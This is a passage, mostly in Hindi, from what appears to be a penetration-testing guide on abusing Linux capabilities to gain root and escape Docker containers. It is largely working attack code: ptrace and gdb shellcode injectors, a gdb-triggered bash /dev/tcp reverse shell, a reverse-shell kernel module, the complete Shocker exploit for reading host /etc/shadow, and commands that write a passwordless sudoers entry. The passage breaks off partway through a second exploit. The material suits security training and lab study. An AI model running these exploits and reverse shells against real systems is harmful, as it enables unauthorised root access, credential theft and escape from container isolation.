        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**बाइनरी के साथ उदाहरण (gdb)**

`gdb` जिसमें `ptrace` की क्षमता है:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

डिबगर पर क्षमता होना केवल समीक्षा के लिए एक संकेत है। जाँचें कि क्या मौजूदा प्रक्रिया उस सटीक फ़ाइल को चला सकती है (समूह और ACL अनुमतियों सहित), और क्या निष्पादन के बाद `CAP_SYS_PTRACE` प्रभावी है, और क्या उच्च विशेषाधिकार वाला लक्ष्य उसी PID नेमस्पेस में दिखाई देता है और उससे अटैच किया जा सकता है। `no_new_privs`, `nosuid` माउंट, क्षमता-बाउंडिंग सेट, Yama, seccomp या LSM नतीजे को बदल सकते हैं। [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) और [कर्नेल के Yama दस्तावेज़](https://docs.kernel.org/admin-guide/LSM/Yama.html) देखें। किसी लक्ष्य से अटैच हुए बिना फ़ाइल और प्रक्रिया का मेटाडेटा सूचीबद्ध करें।

gdb के ज़रिए मेमोरी में इंजेक्ट करने के लिए msfvenom से शेलकोड बनाएँ

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

gdb से रूट प्रक्रिया को डिबग करें और पहले जनरेट की गई gdb पंक्तियों को कॉपी-पेस्ट करें:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**एनवायरनमेंट के साथ उदाहरण (Docker से बाहर निकलना) - gdb का एक और दुरुपयोग**

यदि **GDB** इंस्टॉल है (या आप इसे उदाहरण के लिए `apk add gdb` या `apt install gdb` से इंस्टॉल कर सकते हैं), तो आप **दिखाई देने वाली होस्ट प्रक्रिया को डिबग** कर सकते हैं और उससे `system` फ़ंक्शन कॉल करवा सकते हैं। इसके लिए लक्ष्य के यूज़र नेमस्पेस में प्रभावी `CAP_SYS_PTRACE` और होस्ट PID की दृश्यता आवश्यक है; इसके लिए **नहीं** `CAP_SYS_ADMIN` की आवश्यकता। Yama, नॉन-डंपेबल स्थिति, seccomp और LSM नीति फिर भी अटैच होने से रोक सकते हैं।

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

आप कमांड के निष्पादन का आउटपुट नहीं देख पाएँगे, लेकिन वह उस प्रोसेस द्वारा निष्पादित होगी (इसलिए रिवर्स शेल प्राप्त करें)।

> [!WARNING]
> यदि आपको त्रुटि "वर्तमान संदर्भ में "system" प्रतीक नहीं है।" मिले, तो gdb के माध्यम से किसी प्रोग्राम में शेलकोड लोड करने वाले पिछले उदाहरण को देखें।

**एनवायरनमेंट वाला उदाहरण (Docker ब्रेकआउट) - शेलकोड इंजेक्शन**

आप Docker कंटेनर के अंदर सक्षम क्षमताएँ इस कमांड से देख सकते हैं:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

**प्रोसेस** की सूची बनाएँ जो **होस्ट** पर चल रही हैं `ps -eaf`

1. **आर्किटेक्चर** प्राप्त करें `uname -m`
2. आर्किटेक्चर के लिए **शेलकोड** खोजें ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. किसी प्रोसेस की मेमोरी में **शेलकोड** **इंजेक्ट** करने के लिए **प्रोग्राम** खोजें ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. प्रोग्राम में मौजूद **शेलकोड** को **बदलें** और इसे **कंपाइल** करें `gcc inject.c -o inject`
5. इसे **इंजेक्ट** करें और अपना **शेल** प्राप्त करें: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** किसी प्रोसेस को **कर्नेल मॉड्यूल लोड और अनलोड (`init_module(2)`, `finit_module(2)` और `delete_module(2)` सिस्टम कॉल)** करने की शक्ति देता है, जिससे कर्नेल के मुख्य कार्यों तक सीधी पहुँच मिलती है। यह क्षमता गंभीर सुरक्षा जोखिम पैदा करती है, क्योंकि मॉड्यूल लोड करने से कर्नेल का व्यवहार बदला जा सकता है और आइसोलेशन की सीमाएँ टूट सकती हैं।<sup>[[6]](#references)[[14]](#references)</sup>
सामान्य रूटफुल Linux कंटेनर में, यह **साझा होस्ट कर्नेल** को लक्ष्य बनाता है और इसलिए सीधे ब्रेकआउट का कारण बनता है। यह क्षमता शुरुआती यूज़र नेमस्पेस में प्रभावी होनी चाहिए, क्योंकि मॉड्यूल लोड करना नेमस्पेस के अनुसार अलग नहीं होता। gVisor, Kata या Hyper-V जैसे यूज़रस्पेस-कर्नेल या VM-आइसोलेटेड रनटाइम से यह बदल जाता है कि किस कर्नेल सीमा तक पहुँचा जा सकता है। मॉड्यूल लोड करना फिर भी `modules_disabled`, कर्नेल लॉकडाउन, हस्ताक्षर प्रवर्तन, seccomp या LSM द्वारा रोका जा सकता है।<sup>[[14]](#references)</sup>

**बाइनरी वाला उदाहरण**

अगले उदाहरण में बाइनरी **`python`** के पास यह क्षमता है।

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

डिफ़ॉल्ट रूप से, **`modprobe`** कमांड **`/lib/modules/$(uname -r)`** डायरेक्टरी में निर्भरता सूची और मैप फ़ाइलें जाँचती है।\
इसका दुरुपयोग करने के लिए, आइए एक नकली **lib/modules** फ़ोल्डर बनाएँ:

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

फिर **कर्नेल मॉड्यूल कंपाइल करें (नीचे 2 उदाहरण मिलेंगे) और उसे इस फ़ोल्डर में कॉपी करें** :

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

अंत में, इस कर्नेल मॉड्यूल को लोड करने के लिए आवश्यक python कोड चलाएँ:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**बाइनरी वाला उदाहरण 2**

अगले उदाहरण में बाइनरी **`kmod`** के पास यह क्षमता है।

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

जिसका अर्थ है कि कर्नेल मॉड्यूल डालने के लिए **`insmod`** कमांड का उपयोग किया जा सकता है। इस विशेषाधिकार का दुरुपयोग करके **रिवर्स शेल** पाने के लिए नीचे दिया गया उदाहरण अपनाएँ।

**पर्यावरण सहित उदाहरण (Docker ब्रेकआउट)**

आप निम्न कमांड का उपयोग करके Docker कंटेनर के भीतर सक्षम क्षमताएँ जाँच सकते हैं:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

पिछले आउटपुट में आप देख सकते हैं कि **SYS_MODULE** क्षमता सक्षम है।<sup>[[14]](#references)</sup>

ऐसा **कर्नेल मॉड्यूल** **बनाएँ** जो रिवर्स शेल चलाएगा, और उसे **कंपाइल** करने के लिए **Makefile** बनाएँ:

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Makefile में हर make शब्द से पहले का खाली अक्षर **स्पेस नहीं, टैब होना चाहिए**!

इसे कंपाइल करने के लिए `make` चलाएँ।

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

अंत में, एक शेल के भीतर `nc` शुरू करें और दूसरे शेल से **मॉड्यूल लोड करें** ; इससे nc प्रक्रिया में आपको शेल मिल जाएगा:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**इस तकनीक का कोड "Abusing SYS_MODULE Capability" प्रयोगशाला से कॉपी किया गया था** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com)।<sup>[[1]](#references)</sup>

इस तकनीक का एक और उदाहरण [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host) में मिल सकता है

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) किसी प्रक्रिया को **फ़ाइलें पढ़ने और डायरेक्टरी पढ़ने व चलाने की अनुमतियों को दरकिनार** करने देता है। यह `open_by_handle_at(2)` की भी अनुमति देता है, जो उसी माउंट किए गए फ़ाइल सिस्टम के माउंट फ़ाइल डिस्क्रिप्टर के सापेक्ष किसी वैध फ़ाइल हैंडल की व्याख्या करता है। यह प्रक्रिया के माउंट नेमस्पेस के बाहर की हर फ़ाइल को अपने-आप उजागर नहीं करता। फ़ाइल-हैंडल के ज़रिए ब्रेकआउट के लिए इसके अतिरिक्त होस्ट से संबंधित फ़ाइल सिस्टम संदर्भ, वैध या खोजे जा सकने वाले हैंडल, अनुकूल फ़ाइल सिस्टम और स्टोरेज लेआउट, तथा रनटाइम या LSM की कोई रोक न होना भी ज़रूरी है। Docker की ऐतिहासिक "Shocker" तकनीक ने प्रभावित लेआउट में ऐसा संयोजन दिखाया था, जैसा कि [यहाँ](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3) विश्लेषित किया गया है।<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**इसका अर्थ है कि आप फ़ाइल पढ़ने की अनुमति की जाँच और डायरेक्टरी पढ़ने/चलाने की अनुमति की जाँच को दरकिनार कर सकते हैं**।<sup>[[14]](#references)</sup>

इस क्षमता वाले **कस्टम एक्ज़ीक्यूटेबल** के लिए, जाँचें कि वह क्या पढ़ता है और अपने कॉलर को क्या लौटाता है। ऐसा फ़ाइल-स्कैनिंग सहायक, जो कॉलर द्वारा चुना गया संरक्षित पाथनेम और प्रीफ़िक्स की लंबाई स्वीकार करता है, फिर उस प्रीफ़िक्स का पूरा डाइजेस्ट उजागर करता है, फ़ाइल-पठन ऑरेकल की तरह काम कर सकता है: पहले `n-1` बाइट पुनर्प्राप्त करने के बाद, हर संभावित अगली बाइट के लिए उम्मीदवार डाइजेस्ट की तुलना लंबाई `n` के लिए सहायक द्वारा दिए गए डाइजेस्ट से करें। यह किसी क्रिप्टोग्राफ़िक टकराव को खोजने या विशेष रूप से MD5 पर निर्भर नहीं करता; यह चुनी हुई लंबाइयों के साथ बार-बार की गई क्वेरी और दिखाई देने वाले, नियतात्मक डाइजेस्ट पर निर्भर करता है। प्रीफ़िक्स नियंत्रित किए बिना पूरी फ़ाइल का डाइजेस्ट उसी तरीके को संभव नहीं बनाता। पुष्टि करें कि कॉलर सहायक को चला सकता है, उसकी फ़ाइल क्षमता प्रभावी हो जाती है, चुना हुआ पाथ उसके माउंट नेमस्पेस में पहुँच योग्य है और इनपुट/आउटपुट का व्यवहार वास्तव में मौजूद है। निष्क्रिय गणना के दौरान केवल यह जाँचने के लिए कोई अज्ञात विशेषाधिकार-युक्त सहायक न चलाएँ।

**बाइनरी सहित उदाहरण**

बाइनरी उन फ़ाइलों को पढ़ सकती है जो उसके नेमस्पेस में सुलभ हैं। इसलिए, यदि `tar` जैसी किसी फ़ाइल में यह क्षमता हो, तो वह शैडो फ़ाइल पढ़ सकती है:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**binary2 के साथ उदाहरण**

इस मामले में मान लें कि **`python`** बाइनरी में यह क्षमता है। रूट फ़ाइलों की सूची देखने के लिए आप यह कर सकते हैं:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

और फ़ाइल पढ़ने के लिए आप यह कर सकते हैं:

```python
print(open("/etc/shadow", "r").read())
```

**पर्यावरण में उदाहरण (Docker breakout)**

आप `capsh --print` का उपयोग करके Docker कंटेनर के भीतर सक्षम क्षमताएँ जाँच सकते हैं।<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

पिछले आउटपुट में आप देख सकते हैं कि **DAC_READ_SEARCH** क्षमता सक्षम है। यह DAC पढ़ने/खोजने की जाँचों को बायपास करती है और `open_by_handle_at(2)` की अनुमति देती है; यह अपने-आप में प्रक्रिया-डिबगिंग की क्षमता नहीं है।<sup>[[14]](#references)</sup>

आप जान सकते हैं कि निम्नलिखित एक्सप्लॉइट कैसे काम करता है [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3) में, लेकिन संक्षेप में, **CAP_DAC_READ_SEARCH** बिना अनुमति-जाँच के फ़ाइल सिस्टम में नेविगेट करने देती है और `open_by_handle_at(2)` की अनुमति देती है; संबंधित नेमस्पेस और माउंट उपलब्ध होने पर इससे अन्य प्रक्रियाओं द्वारा खोली गई फ़ाइलें उजागर हो सकती हैं।<sup>[[13]](#references)[[14]](#references)</sup>

होस्ट से फ़ाइलें पढ़ने के लिए इन अनुमतियों का दुरुपयोग करने वाला मूल एक्सप्लॉइट यहाँ मिल सकता है: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); इसके बाद दिया गया **संशोधित संस्करण आपको पढ़ी जाने वाली फ़ाइल को पहले आर्ग्युमेंट के रूप में देने और परिणाम को फ़ाइल में लिखने देता है**।<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> एक्सप्लॉइट को होस्ट पर माउंट की गई किसी चीज़ का पॉइंटर ढूँढ़ना होता है। मूल एक्सप्लॉइट में /.dockerinit फ़ाइल का उपयोग किया गया था और इस संशोधित संस्करण में /etc/hostname का उपयोग होता है। यदि एक्सप्लॉइट काम नहीं कर रहा है, तो शायद आपको कोई दूसरी फ़ाइल सेट करनी होगी। होस्ट पर माउंट की गई फ़ाइल ढूँढ़ने के लिए बस mount कमांड चलाएँ:

![CAP SYS MODULE - CAP DAC READ SEARCH: एक्सप्लॉइट को होस्ट पर माउंट की गई किसी चीज़ का पॉइंटर ढूँढ़ना होता है। मूल एक्सप्लॉइट में /.dockerinit फ़ाइल का उपयोग किया गया था और इस संशोधित संस्करण में ... का उपयोग होता है](<../../images/image (407) (1).png>)

**इस तकनीक का कोड "Abusing DAC_READ_SEARCH Capability" लैब से कॉपी किया गया था** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com)।<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**यह क्षमता फ़ाइल पढ़ने और लिखने की अनुमति-जाँचों तथा अधिकांश निष्पादन-जाँचों को बायपास करती है**; सामान्य फ़ाइल चलाने के लिए अब भी कम-से-कम एक निष्पादन बिट सेट होना ज़रूरी है। यह केवल-पढ़ने के लिए माउंट, अपरिवर्तनीय स्थिति या LSM द्वारा अस्वीकृति को निष्प्रभावी नहीं करती।<sup>[[14]](#references)</sup>

ऐसी फ़ाइलें ढूँढ़ें जिन्हें किसी विशेषाधिकार-प्राप्त समूह की सदस्यता के कारण पढ़ा या लिखा जा सकता है; उपयोगी लक्ष्य, लक्ष्य फ़ाइल के स्वामित्व और मोड बिट्स पर निर्भर करते हैं।<sup>[[14]](#references)</sup>

**बाइनरी के साथ उदाहरण**

इस उदाहरण में vim के पास यह क्षमता है, इसलिए आप _passwd_, _sudoers_ या _shadow_ जैसी कोई भी फ़ाइल संशोधित कर सकते हैं:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**बाइनरी 2 के साथ उदाहरण**

इस उदाहरण में **`python`** बाइनरी के पास यह क्षमता होगी। आप किसी भी फ़ाइल को बदलने के लिए Python का उपयोग कर सकते हैं:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**पर्यावरण + CAP_DAC_READ_SEARCH के साथ उदाहरण (Docker breakout)**

`CAP_DAC_READ_SEARCH` `open_by_handle_at(2)` की अनुमति देता है, लेकिन यह लिखने की अनुमति-जाँचों को **बायपास नहीं** करता। समाधान किए गए हैंडल के ज़रिए लिखने के लिए प्रक्रिया के प्रभावी फ़ाइल-सिस्टम UID/GID या ACL के अनुसार लिखने की पहुँच, अथवा `CAP_DAC_OVERRIDE` भी आवश्यक है। होस्ट से संबंधित फ़ाइल सिस्टम संदर्भ, समर्थित फ़ाइल हैंडल, लिखने योग्य माउंट और रनटाइम/LSM नीति को भी इस कार्रवाई की अनुमति देनी चाहिए। प्रभावी क्षमताओं और पहचान की जाँच करें; इनमें से कोई भी क्षमता अकेले यह साबित नहीं करती कि होस्ट पर लक्ष्य लिखने योग्य है। [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) और [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html) देखें।<sup>[[14]](#references)[[26]](#references)</sup>

सबसे पहले पिछला अनुभाग पढ़ें, जो होस्ट की मनमानी फ़ाइलें पढ़ने के लिए [**DAC_READ_SEARCH क्षमता का दुरुपयोग करता है**](linux-capabilities.md#cap_dac_read_search), और एक्सप्लॉइट **कम्पाइल** करें।\
यह ऐतिहासिक नमूना किसी हल की गई फ़ाइल को `O_RDWR` के साथ खोलने का प्रयास करता है; यह तभी सफल होता है जब पहले बताई गई फ़ाइल सिस्टम और लिखने की अनुमति संबंधी शर्तें पूरी हों:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
